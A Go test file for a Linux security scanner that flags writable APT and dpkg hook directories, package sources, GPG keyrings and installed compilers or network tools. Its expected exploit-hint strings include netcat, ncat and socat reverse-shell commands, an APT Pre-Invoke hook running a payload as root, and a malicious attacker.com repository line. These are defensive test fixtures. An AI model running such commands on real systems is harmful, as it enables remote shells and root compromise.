package scanners

import (
	"bytes"
	"encoding/json"
	"fmt"
	"os"
	"path/filepath"
	"strings"
	"syscall"
	"testing"
	"time"
)

// TestPackages executes characterization tests for scanners/packages.go (M11 Wave 2).
func TestPackages(t *testing.T) {
	origDoas := doasConfigPath
	doasConfigPath = filepath.Join(t.TempDir(), "no-doas.conf")
	t.Cleanup(func() { doasConfigPath = origDoas })

	t.Run("T0.5.1_Positive", testPackagesPositive)
	t.Run("T0.5.2_NegativeBoundary", testPackagesNegativeBoundary)
	t.Run("T0.5.3_EmptyMissing", testPackagesEmptyMissing)
	t.Run("T0.5.4_Malformed", testPackagesMalformed)
	t.Run("T0.5.5_LongLine", testPackagesLongLine)
	t.Run("T0.5.6_PermissionDenied", testPackagesPermissionDenied)
	t.Run("T0.5.7_Symlinks", testPackagesSymlinks)
	t.Run("T0.5.8_HostExecution", testPackagesHostExecution)
	t.Run("T0.5.9_DACAndCanWrite", testPackagesDACAndCanWrite)
	t.Run("T0.5.10_GoldenJSON", testPackagesGoldenJSON)
}

func createPackageTestDir(t *testing.T, path string, mode os.FileMode) {
	t.Helper()
	if err := os.MkdirAll(path, 0755); err != nil {
		t.Fatalf("failed to create dir %s: %v", path, err)
	}
	if mode != 0755 {
		if err := os.Chmod(path, mode); err != nil {
			t.Fatalf("failed to chmod dir %s: %v", path, err)
		}
	}
	t.Cleanup(func() {
		_ = os.Chmod(path, 0755)
	})
}

func createPackageTestFile(t *testing.T, path string, content string, mode os.FileMode) {
	t.Helper()
	if err := os.MkdirAll(filepath.Dir(path), 0755); err != nil {
		t.Fatalf("failed to create parent dir for %s: %v", path, err)
	}
	if err := os.WriteFile(path, []byte(content), mode); err != nil {
		t.Fatalf("failed to write file %s: %v", path, err)
	}
	if err := os.Chmod(path, mode); err != nil {
		t.Fatalf("failed to chmod file %s: %v", path, err)
	}
	t.Cleanup(func() {
		_ = os.Chmod(path, 0644)
	})
}

func setupPackageTestEnv(t *testing.T) string {
	t.Helper()
	tmpDir := t.TempDir()

	origTargets := targetPackagePaths
	t.Cleanup(func() {
		targetPackagePaths = origTargets
	})

	InitUserContext()
	origCtx := cachedUserCtx
	cachedUserCtx = &UserContext{
		UID:      99999,
		GID:      99999,
		Username: "talariatest",
		GIDs:     map[int]bool{99999: true},
	}
	t.Cleanup(func() {
		cachedUserCtx = origCtx
	})

	origMask := AuditCfg.MaskSecrets
	AuditCfg.MaskSecrets = false
	t.Cleanup(func() {
		AuditCfg.MaskSecrets = origMask
	})

	return tmpDir
}

func normalizePackageResult(r PackageAuditResult, tmpDir string) PackageAuditResult {
	norm := r
	cleanTmp := filepath.Clean(tmpDir)
	for _, td := range []string{tmpDir, cleanTmp} {
		norm.Path = strings.ReplaceAll(norm.Path, td, "<TMPDIR>")
		norm.Reason = strings.ReplaceAll(norm.Reason, td, "<TMPDIR>")
		norm.Remediation = strings.ReplaceAll(norm.Remediation, td, "<TMPDIR>")
		norm.ExploitHint = strings.ReplaceAll(norm.ExploitHint, td, "<TMPDIR>")
	}
	return norm
}

type packageMockFileInfo struct {
	name    string
	size    int64
	mode    os.FileMode
	modTime time.Time
	isDir   bool
	sys     any
}

func (m packageMockFileInfo) Name() string       { return m.name }
func (m packageMockFileInfo) Size() int64        { return m.size }
func (m packageMockFileInfo) Mode() os.FileMode  { return m.mode }
func (m packageMockFileInfo) ModTime() time.Time { return m.modTime }
func (m packageMockFileInfo) IsDir() bool        { return m.isDir }
func (m packageMockFileInfo) Sys() any           { return m.sys }

func testPackagesPositive(t *testing.T) {
	t.Run("HookDir", testPackagesPositiveHookDir)
	t.Run("ConfigFile", testPackagesPositiveConfigFile)
	t.Run("ChildDropIn", testPackagesPositiveChildDropIn)
	t.Run("Compilers", testPackagesPositiveCompilers)
}

func testPackagesPositiveHookDir(t *testing.T) {
	tmpDir := setupPackageTestEnv(t)
	hookDir := filepath.Join(tmpDir, "apt.conf.d")
	createPackageTestDir(t, hookDir, 0777)

	targetPackagePaths = []packageTarget{
		{
			ToolName:    "apt",
			Path:        hookDir,
			IsHookDir:   true,
			RiskLevel:   "CRITICAL",
			Reason:      "APT configuration & hook directory is writable.",
			ExploitHint: "echo 'payload' > " + filepath.Join(hookDir, "00exploit"),
		},
	}
	t.Setenv("PATH", t.TempDir())

	results, err := ScanPackages()
	if err != nil {
		t.Fatalf("unexpected ScanPackages error: %v", err)
	}
	if len(results) != 1 {
		t.Fatalf("expected 1 finding, got %d: %+v", len(results), results)
	}

	res := results[0]
	if res.Name != "apt" || res.Path != hookDir || res.RiskLevel != "CRITICAL" {
		t.Errorf("unexpected target fields: %+v", res)
	}
	if !res.IsDangerous || !res.IsHookDir {
		t.Errorf("expected IsDangerous=true and IsHookDir=true: %+v", res)
	}
	expRem := fmt.Sprintf("chown root:root %s && chmod 0755 %s", hookDir, hookDir)
	if res.Remediation != expRem {
		t.Errorf("expected Remediation %q, got %q", expRem, res.Remediation)
	}
	if res.ComplianceTag != "CIS-Linux-1.2.1 / DISA-STIG-V-230260" {
		t.Errorf("unexpected ComplianceTag: %q", res.ComplianceTag)
	}
}

func testPackagesPositiveConfigFile(t *testing.T) {
	tmpDir := setupPackageTestEnv(t)
	cfgFile := filepath.Join(tmpDir, "sources.list")
	createPackageTestFile(t, cfgFile, "deb http://example.com/ main\n", 0666)

	targetPackagePaths = []packageTarget{
		{
			ToolName:    "apt",
			Path:        cfgFile,
			IsHookDir:   false,
			RiskLevel:   "HIGH",
			Reason:      "APT sources.list repository file is writable by unprivileged user.",
			ExploitHint: "Inject malicious mirror",
		},
	}
	t.Setenv("PATH", t.TempDir())

	results, err := ScanPackages()
	if err != nil {
		t.Fatalf("unexpected ScanPackages error: %v", err)
	}
	if len(results) != 1 {
		t.Fatalf("expected 1 finding, got %d: %+v", len(results), results)
	}

	res := results[0]
	if res.Name != "apt" || res.Path != cfgFile || res.RiskLevel != "HIGH" {
		t.Errorf("unexpected target fields: %+v", res)
	}
	if !res.IsDangerous || res.IsHookDir {
		t.Errorf("expected IsDangerous=true and IsHookDir=false: %+v", res)
	}
	expRem := fmt.Sprintf("chown root:root %s && chmod 0755 %s", cfgFile, cfgFile)
	if res.Remediation != expRem {
		t.Errorf("expected Remediation %q, got %q", expRem, res.Remediation)
	}
}

func testPackagesPositiveChildDropIn(t *testing.T) {
	tmpDir := setupPackageTestEnv(t)
	parentDir := filepath.Join(tmpDir, "trusted.gpg.d")
	createPackageTestDir(t, parentDir, 0755)
	dropIn := filepath.Join(parentDir, "00evil.gpg")
	createPackageTestFile(t, dropIn, "fake key", 0666)

	targetPackagePaths = []packageTarget{
		{
			ToolName:    "apt",
			Path:        parentDir,
			IsHookDir:   false,
			RiskLevel:   "HIGH",
			Reason:      "APT trusted GPG keyring directory is writable.",
			ExploitHint: "cp /tmp/evil.gpg /etc/apt/trusted.gpg.d/",
		},
	}
	t.Setenv("PATH", t.TempDir())

	results, err := ScanPackages()
	if err != nil {
		t.Fatalf("unexpected ScanPackages error: %v", err)
	}
	if len(results) != 1 {
		t.Fatalf("expected 1 finding for child drop-in, got %d: %+v", len(results), results)
	}

	res := results[0]
	if res.Path != dropIn || res.RiskLevel != "HIGH" || !res.IsDangerous {
		t.Errorf("unexpected child drop-in finding: %+v", res)
	}
	expReason := fmt.Sprintf("Existing package configuration file '%s' is writable by unprivileged user.", dropIn)
	if res.Reason != expReason {
		t.Errorf("expected Reason %q, got %q", expReason, res.Reason)
	}
	expRem := fmt.Sprintf("chown root:root %s && chmod 0644 %s", dropIn, dropIn)
	if res.Remediation != expRem {
		t.Errorf("expected Remediation %q, got %q", expRem, res.Remediation)
	}
}

func testPackagesPositiveCompilers(t *testing.T) {
	tmpDir := t.TempDir()
	binDir := filepath.Join(tmpDir, "bin")
	createPackageTestDir(t, binDir, 0755)

	tools := []string{"gcc", "clang", "make", "nc", "ncat", "socat", "gdb"}
	for _, tool := range tools {
		createPackageTestFile(t, filepath.Join(binDir, tool), "#!/bin/sh\nexit 0\n", 0755)
	}
	t.Setenv("PATH", binDir)

	results := ScanCompilers(false)
	if len(results) != len(tools) {
		t.Fatalf("expected %d compiler findings, got %d: %+v", len(tools), len(results), results)
	}

	foundMap := make(map[string]PackageAuditResult)
	for _, r := range results {
		foundMap[r.Name] = r
		if r.RiskLevel != "INFO" || !r.IsDangerous {
			t.Errorf("expected INFO and dangerous for compiler %s: %+v", r.Name, r)
		}
		if !strings.HasSuffix(r.Reason, " Facilitates local payload compilation and operational weaponization.") {
			t.Errorf("reason missing weaponization suffix for %s: %s", r.Name, r.Reason)
		}
		expRem := fmt.Sprintf("Restrict compiler execution to administrators: chmod 0700 %s", r.Path)
		if r.Remediation != expRem {
			t.Errorf("unexpected Remediation for %s: %s", r.Name, r.Remediation)
		}
	}

	assertCompilerHints(t, foundMap)
}

func assertCompilerHints(t *testing.T, m map[string]PackageAuditResult) {
	t.Helper()
	expectedHints := map[string]string{
		"gcc":   "gcc -o /tmp/exploit /tmp/exploit.c",
		"clang": "clang -o /tmp/exploit /tmp/exploit.c",
		"make":  "make -f /tmp/Makefile",
		"nc":    "nc -e /bin/bash <attacker-ip> <port>",
		"ncat":  "ncat -e /bin/bash <attacker-ip> <port>",
		"socat": "socat exec:'bash -li',pty,stderr,setsid,sigint,sane tcp:<attacker-ip>:<port>",
		"gdb":   "gdb --help",
	}
	for name, wantHint := range expectedHints {
		res, ok := m[name]
		if !ok {
			t.Errorf("missing tool in results: %s", name)
			continue
		}
		if res.ExploitHint != wantHint {
			t.Errorf("tool %s expected hint %q, got %q", name, wantHint, res.ExploitHint)
		}
	}
}

func testPackagesNegativeBoundary(t *testing.T) {
	t.Run("BenignPaths", testPackagesNegativeBenignPaths)
	t.Run("NonExecCompilers", testPackagesNegativeNonExecCompilers)
	t.Run("MaskSecrets", testPackagesNegativeMaskSecrets)
}

func testPackagesNegativeBenignPaths(t *testing.T) {
	tmpDir := setupPackageTestEnv(t)
	benignDir := filepath.Join(tmpDir, "benign_conf_dir")
	createPackageTestDir(t, benignDir, 0755)

	benignFile := filepath.Join(benignDir, "clean.conf")
	createPackageTestFile(t, benignFile, "# clean\n", 0644)

	benignSubdir := filepath.Join(benignDir, "nested_dir")
	createPackageTestDir(t, benignSubdir, 0777)

	targetPackagePaths = []packageTarget{
		{
			ToolName:  "apt",
			Path:      benignDir,
			IsHookDir: true,
			RiskLevel: "CRITICAL",
		},
	}
	t.Setenv("PATH", t.TempDir())

	results, err := ScanPackages()
	if err != nil {
		t.Fatalf("unexpected ScanPackages error: %v", err)
	}
	if len(results) != 0 {
		t.Fatalf("expected 0 findings for benign non-writable dir/file, got %d: %+v", len(results), results)
	}
}

func testPackagesNegativeNonExecCompilers(t *testing.T) {
	tmpDir := t.TempDir()
	binDir := filepath.Join(tmpDir, "bin")
	createPackageTestDir(t, binDir, 0755)

	createPackageTestFile(t, filepath.Join(binDir, "gcc"), "echo plain text\n", 0644)
	createPackageTestFile(t, filepath.Join(binDir, "nc"), "echo plain text\n", 0644)
	t.Setenv("PATH", binDir)

	results := ScanCompilers(false)
	if len(results) != 0 {
		t.Fatalf("expected 0 compiler findings for non-executable binaries, got %d: %+v", len(results), results)
	}
}

func testPackagesNegativeMaskSecrets(t *testing.T) {
	tmpDir := t.TempDir()
	binDir := filepath.Join(tmpDir, "bin")
	createPackageTestDir(t, binDir, 0755)

	createPackageTestFile(t, filepath.Join(binDir, "gcc"), "#!/bin/sh\nexit 0\n", 0755)
	t.Setenv("PATH", binDir)

	results := ScanCompilers(true)
	if len(results) != 1 {
		t.Fatalf("expected 1 compiler result, got %d", len(results))
	}

	r := results[0]
	if r.IsDangerous {
		t.Errorf("expected IsDangerous=false in audit mode: %+v", r)
	}
	if r.ExploitHint != "" {
		t.Errorf("expected empty ExploitHint in audit mode, got %q", r.ExploitHint)
	}
	if strings.Contains(r.Reason, "weaponization") {
		t.Errorf("reason should not mention weaponization in audit mode: %s", r.Reason)
	}
}

func testPackagesEmptyMissing(t *testing.T) {
	tmpDir := setupPackageTestEnv(t)
	emptyDir := filepath.Join(tmpDir, "empty_dir")
	createPackageTestDir(t, emptyDir, 0755)

	targetPackagePaths = []packageTarget{
		{
			ToolName:  "apt",
			Path:      filepath.Join(tmpDir, "nonexistent_dir"),
			IsHookDir: true,
		},
		{
			ToolName:  "yum",
			Path:      emptyDir,
			IsHookDir: true,
		},
	}
	t.Setenv("PATH", "")

	results, err := ScanPackages()
	if err != nil {
		t.Fatalf("unexpected ScanPackages error: %v", err)
	}
	if len(results) != 0 {
		t.Fatalf("expected 0 findings for missing/empty targets, got %d: %+v", len(results), results)
	}

	compilers := ScanCompilers(false)
	if len(compilers) != 0 {
		t.Fatalf("expected 0 compiler findings when PATH is empty, got %d", len(compilers))
	}
}

func testPackagesMalformed(t *testing.T) {
	t.Run("NilUserCtx", testPackagesMalformedNilUserCtx)
	t.Run("FileInfoSys", testPackagesMalformedFileInfoSys)
}

func testPackagesMalformedNilUserCtx(t *testing.T) {
	tmpDir := setupPackageTestEnv(t)
	hookDir := filepath.Join(tmpDir, "apt.conf.d")
	createPackageTestDir(t, hookDir, 0777)

	targetPackagePaths = []packageTarget{
		{
			ToolName:  "apt",
			Path:      hookDir,
			IsHookDir: true,
		},
	}
	t.Setenv("PATH", t.TempDir())

	origCtx := cachedUserCtx
	cachedUserCtx = nil
	t.Cleanup(func() {
		cachedUserCtx = origCtx
	})

	results, err := ScanPackages()
	if err != nil {
		t.Fatalf("unexpected ScanPackages error with nil user context: %v", err)
	}
	if len(results) != 0 {
		t.Fatalf("expected 0 package target findings when userCtx is nil, got %d", len(results))
	}
}

func testPackagesMalformedFileInfoSys(t *testing.T) {
	ctx := &UserContext{UID: 1000, GID: 1000}

	mNil := packageMockFileInfo{name: "nil_sys", mode: 0777, sys: nil}
	if isStatWritable(mNil, ctx) {
		t.Errorf("expected isStatWritable=false when Sys() is nil")
	}

	mString := packageMockFileInfo{name: "str_sys", mode: 0777, sys: "non_stat_object"}
	if isStatWritable(mString, ctx) {
		t.Errorf("expected isStatWritable=false when Sys() is not *syscall.Stat_t")
	}

	mInt := packageMockFileInfo{name: "int_sys", mode: 0777, sys: 42}
	if isStatWritable(mInt, ctx) {
		t.Errorf("expected isStatWritable=false when Sys() is int")
	}

	mValid := packageMockFileInfo{
		name: "valid_sys",
		mode: 0777,
		sys:  &syscall.Stat_t{Uid: 1000, Gid: 1000},
	}
	if !isStatWritable(mValid, ctx) {
		t.Errorf("expected isStatWritable=true for valid Stat_t with 0777 mode")
	}
}

func testPackagesLongLine(t *testing.T) {
	tmpDir := setupPackageTestEnv(t)
	parentDir := filepath.Join(tmpDir, "dpkg.cfg.d")
	createPackageTestDir(t, parentDir, 0755)

	longName := strings.Repeat("long_dropin_hook_file_name_", 8) + ".conf"
	dropIn := filepath.Join(parentDir, longName)
	createPackageTestFile(t, dropIn, "# hook\n", 0666)

	targetPackagePaths = []packageTarget{
		{
			ToolName:    "dpkg",
			Path:        parentDir,
			IsHookDir:   true,
			RiskLevel:   "CRITICAL",
			Reason:      "DPKG hook configuration directory is writable.",
			ExploitHint: "drop hook",
		},
	}
	t.Setenv("PATH", t.TempDir())

	results, err := ScanPackages()
	if err != nil {
		t.Fatalf("unexpected ScanPackages error: %v", err)
	}
	if len(results) != 1 {
		t.Fatalf("expected 1 finding for long filename drop-in, got %d", len(results))
	}

	res := results[0]
	if res.Path != dropIn {
		t.Errorf("expected Path %q, got %q", dropIn, res.Path)
	}
	if !strings.Contains(res.Reason, dropIn) {
		t.Errorf("expected Reason to contain full path %q: %s", dropIn, res.Reason)
	}
	if !strings.Contains(res.Remediation, dropIn) {
		t.Errorf("expected Remediation to contain full path %q: %s", dropIn, res.Remediation)
	}
}

func testPackagesPermissionDenied(t *testing.T) {
	if os.Getuid() == 0 {
		t.Skip("skipping unreadable directory test under root")
	}

	tmpDir := setupPackageTestEnv(t)
	restrictedDir := filepath.Join(tmpDir, "restricted.d")
	createPackageTestDir(t, restrictedDir, 0755)

	hiddenFile := filepath.Join(restrictedDir, "00hidden.conf")
	createPackageTestFile(t, hiddenFile, "# secret\n", 0666)

	t.Cleanup(func() {
		_ = os.Chmod(restrictedDir, 0755)
	})
	if err := os.Chmod(restrictedDir, 0000); err != nil {
		t.Fatalf("failed to chmod 0000: %v", err)
	}

	targetPackagePaths = []packageTarget{
		{
			ToolName:  "apt",
			Path:      restrictedDir,
			IsHookDir: true,
			RiskLevel: "CRITICAL",
		},
	}
	t.Setenv("PATH", t.TempDir())

	results, err := ScanPackages()
	if err != nil {
		t.Fatalf("ScanPackages must degrade gracefully on unreadable directory: %v", err)
	}
	if len(results) != 0 {
		t.Fatalf("expected 0 findings when directory is unreadable, got %d: %+v", len(results), results)
	}
}

func testPackagesSymlinks(t *testing.T) {
	tmpDir := setupPackageTestEnv(t)
	danglingTopLevel := filepath.Join(tmpDir, "dangling_top.conf")
	if err := os.Symlink(filepath.Join(tmpDir, "ghost"), danglingTopLevel); err != nil {
		t.Fatalf("failed to create top-level dangling symlink: %v", err)
	}

	parentDir := filepath.Join(tmpDir, "hooks.d")
	createPackageTestDir(t, parentDir, 0755)

	circularLink := filepath.Join(parentDir, "loop")
	if err := os.Symlink(".", circularLink); err != nil {
		t.Fatalf("failed to create circular symlink: %v", err)
	}

	danglingChild := filepath.Join(parentDir, "dangling_child")
	if err := os.Symlink(filepath.Join(tmpDir, "ghost2"), danglingChild); err != nil {
		t.Fatalf("failed to create child dangling symlink: %v", err)
	}

	targetPackagePaths = []packageTarget{
		{ToolName: "apt", Path: danglingTopLevel, IsHookDir: false},
		{ToolName: "apt", Path: parentDir, IsHookDir: true},
	}
	t.Setenv("PATH", t.TempDir())

	results, err := ScanPackages()
	if err != nil {
		t.Fatalf("ScanPackages failed on symlinks: %v", err)
	}

	for _, r := range results {
		if r.Path == danglingTopLevel {
			t.Errorf("top-level dangling symlink should be skipped by os.Stat")
		}
	}

	foundLoop := false
	foundDanglingChild := false
	for _, r := range results {
		if r.Path == circularLink {
			foundLoop = true
		}
		if r.Path == danglingChild {
			foundDanglingChild = true
		}
	}
	if !foundLoop || !foundDanglingChild {
		t.Errorf("expected drop-in symlinks to be reported via Lstat info: %+v", results)
	}
}

func testPackagesHostExecution(t *testing.T) {
	savedDoas := doasConfigPath
	doasConfigPath = "/etc/doas.conf"
	defer func() { doasConfigPath = savedDoas }()

	origMask := AuditCfg.MaskSecrets
	defer func() { AuditCfg.MaskSecrets = origMask }()

	AuditCfg.MaskSecrets = false
	results, err := ScanPackages()
	if err != nil {
		t.Fatalf("host ScanPackages failed: %v", err)
	}

	for _, r := range results {
		if r.Name == "" || r.RiskLevel == "" || r.Reason == "" {
			t.Errorf("host finding missing required fields: %+v", r)
		}
		if r.Remediation == "" || r.ComplianceTag == "" {
			t.Errorf("host finding missing governance fields: %+v", r)
		}
	}

	compilers := ScanCompilers(true)
	for _, c := range compilers {
		if c.IsDangerous || c.ExploitHint != "" {
			t.Errorf("masked host compiler finding should not be dangerous or have hint: %+v", c)
		}
	}
}

func testPackagesDACAndCanWrite(t *testing.T) {
	t.Run("CanWriteMatrix", testPackagesDACCanWriteMatrix)
	t.Run("IsStatWritableFS", testPackagesDACIsStatWritableFS)
}

func testPackagesDACCanWriteMatrix(t *testing.T) {
	ctx := &UserContext{UID: 1000, GID: 1000, GIDs: map[int]bool{2000: true}}

	if !ctx.CanWrite(1000, 1000, 0200) {
		t.Errorf("owner should be able to write with 0200")
	}
	if ctx.CanWrite(1000, 1000, 0077) {
		t.Errorf("owner without owner write bit must be denied even if group/other are writable")
	}
	if !ctx.CanWrite(2000, 1000, 0020) {
		t.Errorf("group member should be able to write with 0020 (primary GID)")
	}
	if !ctx.CanWrite(3000, 2000, 0020) {
		t.Errorf("supplementary group member should be able to write with 0020")
	}
	if ctx.CanWrite(3000, 2000, 0007) {
		t.Errorf("group member without group write bit must be denied even if other is writable")
	}
	if !ctx.CanWrite(4000, 5000, 0002) {
		t.Errorf("other user should be able to write with 0002")
	}
	if ctx.CanWrite(4000, 5000, 0770) {
		t.Errorf("other user should be denied when other write bit is missing")
	}

	rootCtx := &UserContext{UID: 0, GID: 0}
	if !rootCtx.CanWrite(1000, 1000, 0000) {
		t.Errorf("root UID 0 must bypass DAC write checks")
	}
}

func testPackagesDACIsStatWritableFS(t *testing.T) {
	tmpDir := t.TempDir()
	myUID := os.Getuid()
	myGID := os.Getgid()

	fOwnerWrite := filepath.Join(tmpDir, "owner_write")
	createPackageTestFile(t, fOwnerWrite, "data", 0200)
	infoOW, _ := os.Stat(fOwnerWrite)

	fOwnerNoWrite := filepath.Join(tmpDir, "owner_nowrite")
	createPackageTestFile(t, fOwnerNoWrite, "data", 0577)
	infoONW, _ := os.Stat(fOwnerNoWrite)

	fWorldWrite := filepath.Join(tmpDir, "world_write")
	createPackageTestFile(t, fWorldWrite, "data", 0666)
	infoWW, _ := os.Stat(fWorldWrite)

	ctxOwner := &UserContext{UID: myUID, GID: myGID}
	if !isStatWritable(infoOW, ctxOwner) {
		t.Errorf("expected isStatWritable=true for owner_write")
	}
	if isStatWritable(infoONW, ctxOwner) {
		t.Errorf("expected isStatWritable=false for owner_nowrite")
	}

	ctxOther := &UserContext{UID: myUID + 8888, GID: myGID + 8888, GIDs: map[int]bool{}}
	if !isStatWritable(infoWW, ctxOther) {
		t.Errorf("expected isStatWritable=true for world_write from other user")
	}
}

func buildGoldenPackagesRecords(t *testing.T, tmpDir string) []PackageAuditResult {
	t.Helper()

	hookDir := filepath.Join(tmpDir, "apt.conf.d")
	createPackageTestDir(t, hookDir, 0777)

	sourcesDir := filepath.Join(tmpDir, "sources.list.d")
	createPackageTestDir(t, sourcesDir, 0755)

	dropIn := filepath.Join(sourcesDir, "00exploit")
	createPackageTestFile(t, dropIn, "# repo\n", 0666)

	binDir := filepath.Join(tmpDir, "bin")
	createPackageTestDir(t, binDir, 0755)
	createPackageTestFile(t, filepath.Join(binDir, "gcc"), "#!/bin/sh\nexit 0\n", 0755)
	createPackageTestFile(t, filepath.Join(binDir, "make"), "#!/bin/sh\nexit 0\n", 0755)

	t.Setenv("PATH", binDir)
	targetPackagePaths = []packageTarget{
		{
			ToolName:    "apt",
			Path:        hookDir,
			IsHookDir:   true,
			RiskLevel:   "CRITICAL",
			Reason:      "APT configuration & hook directory is writable. Dropping an APT config allows arbitrary command execution as root during package operations.",
			ExploitHint: "echo 'APT::Update::Pre-Invoke {\"/tmp/payload.sh\";};' > /etc/apt/apt.conf.d/00exploit",
		},
		{
			ToolName:    "apt",
			Path:        sourcesDir,
			IsHookDir:   false,
			RiskLevel:   "HIGH",
			Reason:      "APT sources.list.d repository directory is writable. An unprivileged user can inject malicious package repositories.",
			ExploitHint: "echo 'deb http://attacker.com/ debian main' > /etc/apt/sources.list.d/evil.list",
		},
	}

	cachedUserCtx = &UserContext{
		UID:      99999,
		GID:      99999,
		Username: "goldenuser",
		GIDs:     map[int]bool{99999: true},
	}

	AuditCfg.MaskSecrets = false
	rawDefault, err := ScanPackages()
	if err != nil {
		t.Fatalf("failed ScanPackages in golden run: %v", err)
	}

	rawMasked := ScanCompilers(true)

	var allResults []PackageAuditResult
	for _, r := range rawDefault {
		allResults = append(allResults, normalizePackageResult(r, tmpDir))
	}
	for _, r := range rawMasked {
		allResults = append(allResults, normalizePackageResult(r, tmpDir))
	}

	return allResults
}

func testPackagesGoldenJSON(t *testing.T) {
	tmpDir := setupPackageTestEnv(t)
	records := buildGoldenPackagesRecords(t, tmpDir)

	buf := &bytes.Buffer{}
	enc := json.NewEncoder(buf)
	enc.SetEscapeHTML(false)
	enc.SetIndent("", "  ")
	if err := enc.Encode(records); err != nil {
		t.Fatalf("failed to encode golden records: %v", err)
	}

	goldenPath := filepath.Join("testdata", "char_packages.json")
	wantBytes, err := os.ReadFile(goldenPath)
	if err != nil {
		t.Fatalf("failed to read golden file %s: %v", goldenPath, err)
	}

	gotStr := strings.TrimSpace(buf.String())
	wantStr := strings.TrimSpace(string(wantBytes))
	if gotStr != wantStr {
		t.Fatalf("golden mismatch for %s:\n--- GOT ---\n%s\n--- WANT ---\n%s", goldenPath, gotStr, wantStr)
	}
}
